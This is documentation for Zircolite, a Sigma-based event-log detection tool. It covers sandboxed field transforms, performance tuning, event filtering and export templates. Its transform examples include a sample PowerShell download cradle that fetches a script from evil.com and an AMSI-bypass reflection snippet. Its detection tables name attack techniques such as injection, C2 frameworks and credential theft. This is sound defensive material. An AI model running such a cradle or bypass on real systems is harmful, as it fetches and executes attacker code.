# Advanced use

## Field transforms

A transform runs a small Python function on a field as events are ingested, in a
[RestrictedPython](https://restrictedpython.readthedocs.io/) sandbox. It can decode Base64 or hex,
extract IOCs, categorise values or flag attack techniques. Most write to a **new** field, which
rules and SQL match like any other.

Zircolite ships 55 transforms in 11 categories, all off by default except the two Auditd ones.
They are defined in `config/config.yaml`, with most of their code in `config/transforms/`.

![Catalogue transforms read CommandLine, Image and QueryName and add new fields beside them, such as Image_TyposquatDetect, which a rule then matches](pics/transforms.svg)

### Enabling transforms

From the command line, by category:

```shell
python3 zircolite.py --transform-list                                    # show categories
python3 zircolite.py --events logs/ --transform-category commandline --transform-category process
python3 zircolite.py --events logs/ --all-transforms                     # everything
```

Or in `config/config.yaml`:

```yaml
transforms_enabled: true

enabled_transforms:
  - proctitle                # Auditd
  - cmd
  # - CommandLine_b64decoded
  # - Image_LOLBinMatch
```

`--transform-category` respects each transform's `source_condition`; `--all-transforms` ignores
it. On XML and CSV input only `--all-transforms` enables the shipped transforms, since none lists
those inputs.

### Defining a transform

Each transform is attached to a field and holds inline code (`type: python`) or names a
file (`type: python_file`):

```yaml
transforms:
  Image:
    - info: "Extract executable name from Image path"
      type: python_file
      file: image_exename.py
      alias: true
      alias_name: Image_ExeName
      source_condition: [evtx_input, json_input]
      enabled: true
```

| Key | Purpose |
|-----|---------|
| `info` | Short description |
| `type` | `python` (inline `code:`) or `python_file` (load `file:`) |
| `code` | Inline code, with `type: python` |
| `file` | A `.py` file, relative to `transforms_dir`, with `type: python_file` |
| `alias` | `true` writes to a new field; `false` replaces the value |
| `alias_name` | The new field's name, with `alias: true` |
| `source_condition` | Input types it applies to: `evtx_input`, `json_input`, `json_array_input`, `xml_input`, `csv_input`, `sysmon_linux_input`, `auditd_input`, `evtxtract_input`. Saved databases were transformed by the run that built them |
| `enabled` | Whether it runs, when the file has no `enabled_transforms` list. The shipped one has a list, which decides alone |

`transforms_dir` defaults to `transforms/` beside the config file. An absolute path works too.
Transforms run before [splitting](Usage.md#field-splitting).

### Writing transform functions

The function is named `transform` and takes one argument, the field's value. Numbers can
arrive as numbers; use `str(param)` when you expect text.

- **Allowed:** common built-ins (`len`, `int`, `str`, `tuple`, `enumerate`, `min`, `sum`, …),
  the modules `re`, `base64` and `chardet` (a vetted part of each) and all of `math`, writes
  into a `dict`, `list` or `set`, and augmented assignment on variables (`x += 1`, …). `--list-builtins`
  below prints the exact set.
- **Missing:** `bytes`, `sorted` and `zip` (RestrictedPython 9 removed them). Decode hex
  with `base64.b16decode(value, casefold=True)`.
- **Blocked:** file and network access, system calls, other imports, and writes to object
  attributes.

![A transform runs inside the RestrictedPython sandbox: a path goes in and the executable name comes out, while file access, imports, network calls and attribute writes are refused](pics/transform-sandbox.svg)

> [!WARNING]
> The sandbox is not a hard security boundary: only use transforms from sources you trust.

Develop against the tester, which uses the same sandbox:

```shell
python3 config/transform_tester.py config/transforms/image_exename.py "C:\Windows\cmd.exe"
python3 config/transform_tester.py my_transform.py --interactive
python3 config/transform_tester.py --list-builtins
```

Return an empty string when nothing matches (so `!= ''` filters) and prefer `alias: true`.

Zircolite remembers a transform's results, so a value of up to 4,096 characters that repeats is
not transformed again. This needs a transform that cannot keep state between calls: only functions,
imports and plain constants at module level, and no `global`, decorator or mutable default. Any
other runs on every value, so keep patterns and lookup tables inside the function.

### The catalogue

Transforms that find several things join them with `|`. Many keep only the first few findings; the
URL, registry path, credential, hex string and Base64 extractors keep everything.

#### Auditd (`auditd`)

These two replace the value instead of adding a field.

| Field | Produces |
|-------|----------|
| `proctitle` | Hex-encoded proctitle decoded to ASCII |
| `cmd` | Hex-encoded cmd decoded to ASCII |

#### Base64 (`base64`)

| Alias field | Produces |
|-------------|----------|
| `CommandLine_b64decoded` | Decoded Base64 found in the command line |
| `ScriptBlockText_b64decoded` | Decoded Base64 found in a PowerShell script block |
| `Payload_b64decoded` | Decoded Base64 found in a payload field |
| `ServiceFileName_b64decoded` | Decoded Base64 found in a service file name |

All four write `b64_detected_cannot_decode` when Base64 is present but does not decode; an
empty value means none was found.

#### Command line (`commandline`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `CommandLine_URLs` | HTTP/HTTPS/FTP URLs | the URLs themselves |
| `CommandLine_RegistryPaths` | Registry key paths | the paths themselves |
| `CommandLine_Length` | Length bucket | `SHORT:` `NORMAL:` `LONG:` `VERY_LONG:` `EXTREME:` + the length |
| `CommandLine_EntropyScore` | Shannon entropy | `LOW:` `MEDIUM:` `NORMAL:` `HIGH:` `VERY_HIGH:` + the score |
| `CommandLine_XORIndicators` | XOR operations and keys | `BXOR_OP` `BYTE_XOR` `XOR_LOOP` `XOR_KEY:<key>` |
| `CommandLine_AMSIBypass` | AMSI bypass techniques | `AMSI_REF` `AMSI_INIT_FAILED` `AMSI_CONTEXT` `AMSI_SCAN_BUFFER` `AMSI_REFLECTION` `AMSI_DLL` |
| `CommandLine_HexStrings` | Hex-encoded strings | `0x_HEX` `CONT_HEX` `DECODED:<text>` |
| `CommandLine_EnvVarObfuscation` | Environment-variable abuse | `ENV_CHAR_EXTRACT` `MULTI_ENV_VAR:<n>` `ENV:<VAR>` |
| `CommandLine_DownloadCradle` | Download cradles | `DOWNLOADSTRING` `DOWNLOADFILE` `DOWNLOADDATA` `INVOKE_WEBREQUEST` `INVOKE_RESTMETHOD` `WEBCLIENT` `BITSTRANSFER` `CERTUTIL_DOWNLOAD` `BITSADMIN_DOWNLOAD` `CURL_WGET` |
| `CommandLine_EvasionTechniques` | Hollowing, injection, ETW | `PROCESS_HOLLOWING` `REFLECTIVE_DLL` `TOKEN_MANIPULATION` `MEMORY_ALLOC` `REMOTE_THREAD` `SYSCALL` `ETW_BYPASS` |
| `CommandLine_LateralMovement` | Remote-execution tooling | `LATERAL:` + `PSEXEC` `REMOTE_SERVICE` `WMI` `WINRM` `RDP` `SMB` `SSH` `DCOM` `AT_REMOTE` |
| `CommandLine_DataStaging` | Collection before exfiltration | `STAGING:` + `ARCHIVE` `BULK_COPY` `DB_DUMP` `EMAIL_COLLECT` `FILE_HUNT` `AD_DUMP` |
| `CommandLine_C2Indicators` | C2 framework fingerprints | `C2:` + `COBALT_STRIKE` `METASPLOIT` `SLIVER` `EMPIRE` `HAVOC` `COVENANT` `GENERIC_PIPE` |
| `CommandLine_PersistenceCategory` | Persistence mechanisms | `PERSIST:` + `SCHED_TASK` `SERVICE` `REG_RUN` `WMI_SUB` `STARTUP_FOLDER` `DLL_SEARCH` `CRON` `SYSTEMD` `LAUNCH_AGENT` `BOOT` |
| `CommandLine_ReconIndicators` | Reconnaissance commands | `RECON:` + `SYSINFO` `NETWORK` `USER_ENUM` `DOMAIN` `SHARE` `PROCESS` `SECURITY` |
| `CommandLine_ConcatDeobfuscate` | Concatenation obfuscation | `DEOBF:CARET` `DEOBF:CONCAT:<reconstructed>` `DEOBF:FORMAT_OP` `DEOBF:BACKTICK` `DEOBF:ENV_SUBSTR` |
| `CommandLine_CryptoMining` | Mining pools, wallets, miners | `MINING:PROTOCOL` `MINING:POOL:<name>` `MINING:TOOL:<name>` `MINING:MINER_ARGS` and `MINING:WALLET:` + `MONERO` `BITCOIN` `ETHEREUM` |
| `CommandLine_InjectionTechnique` | Injection technique class | `INJECT:` + `CLASSIC` `ALLOC_WRITE` `HOLLOWING` `APC` `THREAD_HIJACK` `CALLBACK` `MAPPING` `ETW_BYPASS` `SHELLCODE_ALLOC` |

#### Credentials (`credentials`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `CommandLine_Extracted_Creds` | Credentials passed to `net`, `wmic`, `psexec`, `schtasks` | the matched credential strings |

#### Process (`process`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `Image_ExeName` | — | the executable name, without the path |
| `Image_LOLBinMatch` | Living-off-the-land binaries | `LOLBIN:<name>` |
| `Image_TyposquatDetect` | Typosquatted process names | `TYPOSQUAT:<target>(<techniques>)`, techniques among `HOMOGLYPH` `CHAR_ADD` `CHAR_OMIT` `CHAR_SWAP` |
| `Image_PathAnomaly` | Execution from odd locations | `TEMP_DIR` `WINDOWS_TEMP` `USER_TEMP` `APPDATA` `DOWNLOADS` `USER_DESKTOP` `USER_MEDIA_DIR` `RECYCLE_BIN` `PUBLIC_PROFILE` `PERFLOGS` |
| `Image_StagingDirectory` | Known staging directories | `STAGING:` + `ProgramData` `WindowsTemp` `RootTemp` `PerfLogs` `PublicProfile` `RecycleBin` `UNC_Path` `LinuxTmp` `DevShm` `VendorFolder` |
| `Image_MasqueradeDetect` | System binaries in the wrong directory | `MASQUERADE:<exe_name>` |
| `ParentImage_ExeName` | — | the parent executable name |
| `ParentImage_SpawnAnomaly` | Suspicious parents | `ANOMALY:` + `OFFICE_SPAWN` `BROWSER_SPAWN` `PDF_SPAWN` `SCRIPT_CHAIN` `WMI_SPAWN` `TASK_SPAWN` `JAVA_SPAWN` |

`Image_TyposquatDetect` compares names against impersonation targets of five characters or
more, and never flags the legitimate executables it whitelists, short names such as `cmd`
and `wmic` among them.

#### PowerShell (`powershell`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `ScriptBlockText_ObfuscationIndicators` | Obfuscation constructs | `CHAR_SUBST` `STR_CONCAT` `JOIN_OP` `FORMAT_STR` `VAR_SUBST` `ENC_CMD` `GZIPSTREAM` `FROMBASE64` `IO_COMPRESSION` `DEFLATESTREAM` `MEMORYSTREAM` |
| `ScriptBlockText_XORPatterns` | XOR keys and loops | `XOR_KEY:<key>` `XOR_LOOP` `BYTE_ARRAY_XOR` `COMMON_XOR_KEY:<key>` |
| `ScriptBlockText_ReflectionAbuse` | .NET reflection abuse | `ASSEMBLY_LOAD` `DYNAMIC_LOAD` `TYPE_REFLECTION` `INVOKE_METHOD` `GET_MEMBER` `DELEGATE_CREATION` |
| `ScriptBlockText_ShellcodeIndicators` | Shellcode execution | `EXEC_MEMORY_ALLOC` `KERNEL32_REF` `NTDLL_REF` `CREATE_THREAD` `NOP_SLED` `MEMORY_COPY` `POINTER_OP` |
| `ScriptBlockText_NetworkIOCs` | Embedded IOCs | `IP:<addr>` `URL:<url>` `DOMAIN:<domain>` |
| `ScriptBlockText_StagerDetect` | Stager patterns | `STAGER:` + `REFLECTION_LOAD` `STAGED_IEX` `INMEMORY_NET` `AMSI_THEN_EXEC` `APPDOMAIN` `RUNSPACE` `CLM_BYPASS` `WIN32_API` |
| `ScriptBlockText_PackerIndicators` | Packers and crypters | `PACKER:` + `GZIP` `DEFLATE` `MULTI_ENCODE` `NESTED_IEX` `CUSTOM_ENCODING` `REVERSAL` `VAR_SUBSTITUTION` `INVOKE_OBFUSCATION` `SECURESTRING` |

#### Network (`network`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `QueryName_TLD` | — | the top-level domain |
| `QueryName_EntropyScore` | DGA candidates | the entropy score as a number (`0` when not applicable) |
| `QueryName_TyposquatDetect` | Typosquatted well-known domains | `TYPOSQUAT_<class>:<target>(<techniques>)` and `SUSPICIOUS_TLD:<tld>`. Classes: `GOV_US` `GOV_UK` `GOV_EU` `GOV_FR` `GOV_DE` `BANK` `CRYPTO` `TECH` `EMAIL` `CLOUD` `SECURITY` `SHIPPING`. Techniques: `HOMOGLYPH` `CHAR_SWAP` `CHAR_MANIP` `AFFIX` `EMBEDDED` `SIMILAR` |
| `QueryName_SubdomainAnalysis` | Tunnelling-shaped subdomains | `DNS:DEEP_SUB:<depth>` `DNS:LONG_SUB:<length>` `DNS:HEX_SUBDOMAIN` `DNS:B64_SUBDOMAIN` `DNS:HIGH_ENTROPY_SUB` `DNS:NUMERIC_SUB`, the first four kept |
| `DestinationIp_ObfuscationCheck` | Hex/octal/decimal IP encoding | `OBFUSCATED_IP:<value>` |
| `DestinationPort_Category` | Port purpose | 58 labels: named services (`HTTP` `HTTPS` `SMB` `RDP` `SSH` `WINRM` `KERBEROS` …) plus `WELL_KNOWN`, `EPHEMERAL` and `HIGH_PORT`. The full map is in `config/transforms/destinationport_category.py` |

#### File (`file`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `TargetFileName_URLDecoded` | — | the URL-decoded path |
| `TargetFileName_DoubleExtension` | Double-extension tricks | `DOUBLE_EXT:<ext1>.<ext2>`, e.g. `DOUBLE_EXT:pdf.exe` |
| `TargetFileName_SensitiveFile` | Access to security-sensitive files | `SENSITIVE:` + `CREDENTIAL_STORE` `NTDS` `SSH_KEY` `CERT_PRIVATE` `BROWSER_DATA` `CONFIG` `MEMORY_DUMP` |

#### User and authentication (`user`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `User_Name` | — | the username, without the domain |
| `User_Domain` | — | the domain part of the user field |
| `LogonType_Description` | — | `SYSTEM` `INTERACTIVE` `NETWORK` `BATCH` `SERVICE` `UNLOCK` `NETWORK_CLEARTEXT` `NEW_CREDENTIALS` `REMOTE_INTERACTIVE` `CACHED_INTERACTIVE` `CACHED_REMOTE_INTERACTIVE` `CACHED_UNLOCK`, or `UNKNOWN:<value>` |

#### Hash (`hash`)

| Alias field | Produces |
|-------------|----------|
| `Hash_MD5` | The MD5 value from Sysmon's `Hashes` field |
| `Hash_SHA256` | The SHA256 value from Sysmon's `Hashes` field |

#### Registry (`registry`)

| Alias field | Detects | Values |
|-------------|---------|--------|
| `TargetObject_SuspiciousRegistry` | Persistence keys | `RUN_KEY` `SERVICE_KEY` `IFEO` `APPINIT_DLLS` `WINLOGON` `COM_HIJACK` `SCHED_TASK` `SECURITY_POLICY` |

### Transforms in action

| Input | Result |
|-------|--------|
| `powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://evil.com/mal.ps1')"` | `CommandLine_DownloadCradle` → `DOWNLOADSTRING\|WEBCLIENT`, `CommandLine_URLs` → `http://evil.com/mal.ps1` |
| `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` | `CommandLine_AMSIBypass` → `AMSI_REF\|AMSI_REFLECTION` |
| `C:\Users\Public\svch0st.exe` | `Image_TyposquatDetect` → `TYPOSQUAT:svchost(HOMOGLYPH)` |
| `micros0ft.xyz` | `QueryName_TyposquatDetect` → `TYPOSQUAT_TECH:microsoft(HOMOGLYPH,CHAR_SWAP)\|SUSPICIOUS_TLD:xyz` |

### Querying transform results

New fields are ordinary columns. Keep the database with `--unified-db --dbfile events.db`
and query it:

```sql
-- Obfuscated commands: long and high-entropy
SELECT * FROM logs
WHERE CommandLine_Length LIKE 'EXTREME%' AND CommandLine_EntropyScore LIKE 'VERY_HIGH%';

-- Which injection techniques appear, and how often
SELECT CommandLine_InjectionTechnique, COUNT(*) AS n FROM logs
WHERE CommandLine_InjectionTechnique != '' GROUP BY 1 ORDER BY n DESC;
```

They also appear in `detected_events.json`, under each detection's `matches`:

```shell
# Every LOLBin seen, deduplicated
jq -r '[.[].matches[].Image_LOLBinMatch // empty] | unique | .[]' detected_events.json
```

## Working with large datasets

### Memory usage

Check **Sampled peak RSS** in the [summary](Usage.md#terminal). To reduce memory use,
[filter the input](#filtering) or try these options:

| Option | Effect |
|--------|--------|
| `--working-db disk` | Use temporary files for working databases, especially for large unified scans |
| `--parallel-workers 4` | Limit a larger pool to four workers and their databases |
| `--no-parallel` | Process one file at a time. This also disables EVTX slicing |
| `--slice-size 64` | Use smaller EVTX databases if auto mode chose slices larger than 64 MiB |

**Forwarded events.** Windows Event Forwarding's rendered `Message` can occupy half
the database. If neither you nor your rules need it, add `RenderingInfo` to
`exclusions` in the [field configuration](Usage.md#field-mappings-exclusions-and-aliases).
This also drops rendered level, task, opcode and keyword names from detections,
timelines and packages.

### Automatic processing optimization

Events go into SQLite databases, either one per input file (**per-file**) or one for all of them
(**unified**). Per-file runs can process files in parallel and free each database when its file is
done; a unified database lets [correlation rules](Usage.md#sigma-correlation-rules) span files.

![Per-file: each file gets its own database, processed in parallel. Unified: every file goes into one database, where a correlation can link events from different files](pics/db-layouts.svg)

Auto mode weighs the files against free RAM and CPUs ([or a container's limits](Internals.md#memory-budget)),
then picks the layout and whether to run in parallel:

```text
╭─────────────────────────── Workload ──────────────────────────╮
│ Files     4 (478.2 MB total, avg 119.6 MB)                    │
│ System    33.3 GB RAM available, 10 CPUs                      │
│ Database  per-file                                            │
│           Few large files detected (4 files, avg 119.6 MB)    │
│ Parallel  10 workers                                          │
╰───────────────────────────────────────────────────────────────╯
```

**Layout.** The first line that applies decides:

| Input | Layout |
|-------|--------|
| One file | Per-file |
| Correlation rules are loaded | Unified |
| Under 2 GB of free RAM, or databases estimated at over 85% of it | Per-file |
| 10 files or more, averaging 5 MB or less | Unified, but per-file for EVTX averaging over 1,000 records |
| Fewer than 5 files, averaging 50 MB or more | Per-file |
| 3 files or more, with 8 GB of free RAM | Per-file |
| 10 files or more | Unified |
| Anything else | Per-file |

A database in memory is estimated at 3.5 to 5 times the size of its logs, or 2 to 2.5 times for
EVTX files averaging 100 MB or more.

**Parallelism** applies to per-file runs. Several files, or one EVTX file in slices, run in
parallel unless less than 1 GB is free, CPU and memory do not allow two workers, or the largest
piece would take over 60% of the RAM a run may use.

**Slices.** Workers can share a large EVTX file, even when it is the only input. Each slice has its
own database and ends at about 65,536 records or the slice size, whichever comes first. The
detections still list each rule once per file.
[Some rulesets and outputs](Internals.md#slices-of-large-evtx-files) need whole files, and
`--no-parallel` reads every file whole.

**Slice size.** `--slice-size auto`, the default, cuts at 128 MiB, and at less (down to 16 MiB)
when the input holds under one slice per CPU core or the machine has under about 1 GiB of RAM per
core. Smaller slices spread a small input over more cores: a 157 MiB Sysmon log cut into ten
slices rather than three took a third less time, for about twice the CPU time and memory.

```shell
python3 zircolite.py --events Security.evtx --slice-size 128   # the size of large inputs, on any machine
python3 zircolite.py --events logs/ --slice-size 64            # smaller databases, less memory per worker
```

Where the cut falls can change row IDs and the type of a column that mixes numbers and text. To
repeat a run exactly on another machine, pass the size it printed (`cut into 10 slices of up to
16 MiB`) or recorded in `--performance-json` (`settings.slice_size_mib`).

**Overriding it:**

```shell
python3 zircolite.py --events logs/ --no-auto-mode            # per-file, threads
python3 zircolite.py --events logs/ --unified-db              # one database
python3 zircolite.py --events logs/ --no-parallel             # one file at a time
python3 zircolite.py --events logs/ --parallel-workers 8
python3 zircolite.py --events logs/ --parallel-memory-limit 80
```

With `--no-auto-mode`, files stay separate unless you add `--unified-db`, and slices are cut at
128 MiB.

### Parallel processing

`--executor auto` uses processes for at least two files or slices totalling 32 MiB or more when
CPU and RAM allow two workers, and threads otherwise. Processes speed up large scans, but each
loads its own interpreter and ruleset: budget 128 MB per process plus its database.

`--executor process` requests per-file parallelism even when auto mode would combine files.
Correlation rules in auto mode, `--no-parallel`, `--unified-db`, `--strict` and `--profile-rules`
take precedence.

The largest files start first, so small ones fill the gaps at the end. Above
`--parallel-memory-limit` (85% by default), new files wait until running ones finish.

## Filtering

### Early event filtering

Zircolite drops events that no rule can match **before** flattening and inserting them,
based on their **Channel** and **EventID**.

![The ruleset's channel and EventID pairs act as a sieve: matching events reach SQLite, the rest are dropped before insertion](pics/event-filter.svg)

An event is dropped when no rule claims its channel, or when no rule on that channel can match its
EventID. An event with no usable Channel or EventID is **kept**. Zircolite reports the filter at
load time and its effect in the **Summary**:

```text
Event filter enabled: 38 channels, 36 EventID-bounded (218 channel/eventID pairs)
any EventID allowed on: Security, Windows PowerShell

Log source   412,003 events filtered out (75.0% of events passed the filters)
```

The filter is off:

- with `--no-event-filter`, `event_filter.enabled: false` (in `config/config.yaml`),
  `processing.event_filter_enabled: false` (in `--yaml-config`), `--package` or an all-events
  timeline;
- for Sysmon for Linux and Auditd input, unless `event_filter.filter_all_sources` is set;
- while a correlation rule is loaded, since it may need events no other rule claims;
- when a mapping, alias or active transform can rewrite Channel or EventID (the log says which),
  because the filter reads the raw values;
- when the ruleset names no usable Channel or EventID.

Configurable paths say where to read Channel and EventID, so pre-flattened and ECS logs work as
well as EVTX:

```yaml
event_filter:
  enabled: true
  channel_fields:
    - Event.System.Channel      # EVTX
    - Channel                   # Pre-flattened
    - winlog.channel            # Elastic Winlogbeat
    # … System.Channel, channel, log_name, LogName
  eventid_fields:
    - Event.System.EventID
    - EventID
    - winlog.event_id
    # … seven more
  filter_all_sources: false     # true: filter Sysmon for Linux and Auditd too
```

How the bounds are read from rule SQL is in
[Internals → Event filter bounds](Internals.md#event-filter-bounds).

### File filters

Skip files before they are opened:

```shell
python3 zircolite.py --events logs/ --select sysmon                      # names containing "sysmon"
python3 zircolite.py --events logs/ --select operational --avoid defender
python3 zircolite.py --events logs/ --file-pattern "Security*.evtx"      # a glob
python3 zircolite.py --events logs/ --no-recursion                       # top directory only
```

> [!IMPORTANT]
> `--select` and `--avoid` match the **file name only**, never the directory:
> `--select HOST01` does not select `logs/HOST01/Security.evtx`. Use `--file-pattern`, or
> point `--events` at the directory you want.

### Time filters

Use `--after` (`-A`) and `--before` (`-B`) to exclude events outside a UTC time range.
Give either bound or both in `YYYY-MM-DDTHH:MM:SS` format. Both are inclusive.
When using both, `--after` must be earlier than `--before`.

```shell
python3 zircolite.py --events logs/ -A 2021-06-02T22:40:00 -B 2021-06-02T23:00:00
```

The filter reads the [timestamp column](Usage.md#timestamp-detection) chosen for the run: ISO 8601
with a `Z`, a UTC offset or a space instead of `T`, or Unix time in seconds or milliseconds. If
the column is missing, Zircolite can try another timestamp even when you set `--timefield`.

> [!IMPORTANT]
> Events with no readable timestamp are kept. `--db-input` ignores both bounds.

### Rule selection

These options choose which loaded rules run. Each one tests a rule on its own, and a rule
runs only if it passes them all.

| Option | A rule runs when |
|--------|------------------|
| `-R`, `--rulefilter` | its title contains none of the texts (case-sensitive) |
| `--min-level` | its level is this one or above; no level counts as `informational` |
| `--rule-status` | its status is one of those listed; no status counts as `experimental` |
| `--include-tag` | one of its tags is a listed tag or sits below one at a dot: `attack.t1059` selects `attack.t1059.001`, not `attack.t10590` |
| `--exclude-tag` | none of its tags is, or sits below, a listed tag. Exclusion wins over inclusion |

Tags and statuses ignore case. A rule without tags never passes `--include-tag`. The YAML
keys are `rules.filters`, `min_level`, `status`, `include_tags` and `exclude_tags`.

```shell
python3 zircolite.py --events logs/ --rule-status stable test \
    --exclude-tag detection.threat-hunting --min-level high
```

- Rules with identical SQL run once, under the title of the highest-level one. Selection applies
  first, so leaving one out keeps the others.
- A correlation is selected on its own status, tags and level. Leaving out the rules it refers to
  does not change its alerts.
- When selection removes every rule, the run stops with exit code `1`, unless it writes an
  all-events timeline. A tag that no loaded rule carries is reported.
- `--save-ruleset` writes every converted rule, selected or not. `--test-rules` runs only the
  selected ones.

`--limit N` is not selection: every rule runs, and the output of one matching more than N events
(alerts, for a correlation) is dropped. It counts per database: per file in per-file runs, over all
files in unified ones. It also keeps large EVTX files [whole](#automatic-processing-optimization).
[`--profile-rules`](Usage.md#rule-performance-profiling) shows which rules are slow on your data.

## Templating and formatting

Jinja2 templates reshape detections for other tools:

```shell
python3 zircolite.py --events sample.evtx \
    --template templates/exportForSplunk.tmpl --templateOutput exportForSplunk.json
python3 zircolite.py --events sample.evtx --timesketch
python3 zircolite.py --events sample.evtx --navigator-output
```

Pair one `--templateOutput` with each `--template` to write several at once. The shortcuts write
`timesketch-<RAND>.jsonl` and `navigator-<RAND>.json`, so repeated exports never overwrite each
other.

### Importing a Zircolite timeline into Timesketch

One run can write both the full timeline and a detection feed for
[Timesketch](https://timesketch.org/guides/user/import-from-json-csv/):

```shell
python3 zircolite.py -e logs/ --timeline case.csv \
    -t templates/exportForTimesketch.tmpl -T detections.jsonl
```

| File | Holds | Importing it |
|------|-------|--------------|
| `case.csv` | Every ingested record and correlation alert. An event two rules matched is one row, with `MatchCount` 2 | In Timesketch's header mapping, choose `Timestamp` for `datetime`, `EventTitle` for `message`, and the constant `Event time` for `timestamp_desc` |
| `detections.jsonl` | One row per rule match or correlation alert. An event two rules matched is two rows | Nothing to map: the template takes `message` from the rule title and `datetime` from the `--timefield` value, and sets `timestamp_desc` to `Event time` |

- Timesketch needs an ISO 8601 event time. The timeline puts the rows whose time does not parse
  last and reports their count: review them before importing. For the template, name an ISO 8601
  field with `--timefield`.
- `--timeline-scope` and `--timezone` shape the timeline file only.
- The template keeps a source field that shares a name with Timesketch or rule metadata under a
  `source_` prefix: `message` is the rule title and `source_message` the original log message.
- To compare Windows records across runs, use the host, channel, record ID and time, not `row_id`.

### Available templates

| Template | Output | Use case |
|----------|--------|----------|
| `exportForSplunk.tmpl` | NDJSON | Splunk HEC or bulk import |
| `exportForSplunkWithRuleID.tmpl` | NDJSON | Splunk, with the rule ID |
| `exportForELK.tmpl` | NDJSON | Elasticsearch / ELK |
| `exportForZinc.tmpl` | Bulk JSON | OpenSearch/Elasticsearch bulk API, each record after an `index` action line |
| `exportForTimesketch.tmpl` | NDJSON | Timesketch; shortcut `--timesketch` |
| `exportNDJSON.tmpl` | NDJSON | Generic: rule metadata plus event fields |
| `exportSummaryCSV.tmpl` | CSV | One row per rule, for triage |
| `exportForSARIF.tmpl` | JSON | [SARIF](https://sarifweb.azurewebsites.net/), for CI pipelines; built-in and streamed without retaining matches |
| `exportForAttackNavigator.tmpl` | JSON | [ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/) layer; shortcut `--navigator-output` |

### Append mode

`--template-append` (or `output.template_append: true`) adds to template output instead of
overwriting it:

```shell
python3 zircolite.py --events logs/ \
    --template templates/exportForSplunk.tmpl --templateOutput exportForSplunk.ndjson \
    --template-append
```

> [!WARNING]
> Append only to **line-oriented** output (NDJSON, bulk JSON). `exportForSARIF.tmpl`
> and `exportForAttackNavigator.tmpl` each write one JSON document, which a second run would
> make invalid; `exportSummaryCSV.tmpl` writes its CSV header line again on each appended run.

## Timeline Details and value maps

`config/timeline.yaml` decides what the [timeline](Usage.md#timeline)'s `Details` and
`ExtraFields` columns show. To change it, pass a copy with `--timeline-config`.

```yaml
details:
  skip: [OriginalLogfile, Keywords, Opcode]          # omitted from ExtraFields and default Details
  layouts:
    - when: {Channel: Security, EventID: [4624, 4625]}
      title: Windows logon
      show: [TargetUserName, LogonType, IpAddress, WorkstationName]
value_maps:
  LogonType:
    3: Network
    10: RemoteInteractive
```

- **Layouts.** An event takes the first layout whose `when` fields all hold one of the values
  listed, compared as text and ignoring case. `Details` lists the layout's `show` fields the event
  carries, in that order, and `ExtraFields` the others by name. Without a layout, `Details` lists
  every field. `title` supplies `EventTitle` for an [all-events timeline](Usage.md#all-events-timeline).
- **Shipped layouts** cover Sysmon on Windows and Linux, the common Security, System and PowerShell
  events, Defender detections, BITS jobs, remote desktop sessions, and auditd's SYSCALL, EXECVE and
  account records.
- **Skip list.** Fields that describe the log rather than the activity. A layout's `show` list wins
  over it. Empty fields, and those another column shows, are left out too.
- **Value maps.** After a mapped value, both columns add its meaning in brackets:
  `LogonType: 3 (Network)`. The value itself never changes, and rules always see it as logged.
  Quote a value YAML would read otherwise: `0x18` unquoted is the number 24, and `no` is `false`.

- **Errors.** A wrong key stops the run before any log is read, and the message names it, as
  in `details.layouts[3].show must be a non-empty list`.

## Other tools

[`tools/README.md`](https://github.com/wagga40/Zircolite/tree/master/tools) documents the
repository's own scripts, for the SigmaHQ regression suite and the [benchmarks](Benchmark.md).

Zircolite also runs inside:

- [KAPE](https://www.kroll.com/en/services/cyber-risk/incident-response-litigation-support/kroll-artifact-parser-extractor-kape),
  through a [module](https://github.com/EricZimmerman/KapeFiles/tree/master/Modules/Apps/GitHub);
- [Velociraptor](https://github.com/Velocidex/velociraptor), through an
  [artifact](https://docs.velociraptor.app/exchange/artifacts/pages/windows.eventlogs.zircolite/).
